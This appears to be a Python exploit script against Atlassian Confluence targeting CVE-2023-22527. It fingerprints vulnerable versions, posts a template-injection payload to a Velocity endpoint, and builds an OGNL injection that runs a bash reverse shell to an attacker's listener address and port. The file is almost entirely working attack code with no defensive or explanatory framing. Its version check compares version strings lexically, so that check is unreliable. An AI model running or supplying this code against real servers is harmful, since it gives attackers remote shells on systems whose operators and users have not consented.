import requests, re
from colorama import Fore
from payloads.cve_2023_22527 import get_payload

def check_version(url):
    try:
        r = requests.get(f"{url}/login.action", timeout=10, verify=False)
        version = re.search(r'Confluence ([\d\.]+)', r.text)
        if version and version.group(1) < "8.5.4":
            print(f"{Fore.RED}[!] VULNERABLE → Confluence {version.group(1)} (CVE-2023-22527){Fore.RESET}")
            return True
    except:
        pass
    return False

def exploit_22527(url, lhost, lport):
    payload = get_payload(lhost, lport)
    data = {"queryString": payload}
    try:
        requests.post(f"{url}/template/aui/email/velocity.vm", data=data, timeout=10, verify=False)
        print(f"{Fore.GREEN}[+] CVE-2023-22527 payload sent → check listener!{Fore.RESET}")
    except:
        print(f"{Fore.YELLOW}[-] CVE-2023-22527 failed{Fore.RESET}")

def ognl_injection(url, lhost, lport):
    cmd = "bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'".format(lhost, lport)
    ognl = "#{{''.getClass().forName('java.lang.Runtime').getRuntime().exec('" + cmd + "')}}"
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    data = f"queryString={ognl}"
    try:
        requests.post(f"{url}/", data=data, headers=headers, timeout=10, verify=False)
        print(f"{Fore.GREEN}[+] OGNL injection sent!{Fore.RESET}")
    except:
        print(f"{Fore.YELLOW}[-] OGNL failed{Fore.RESET}")
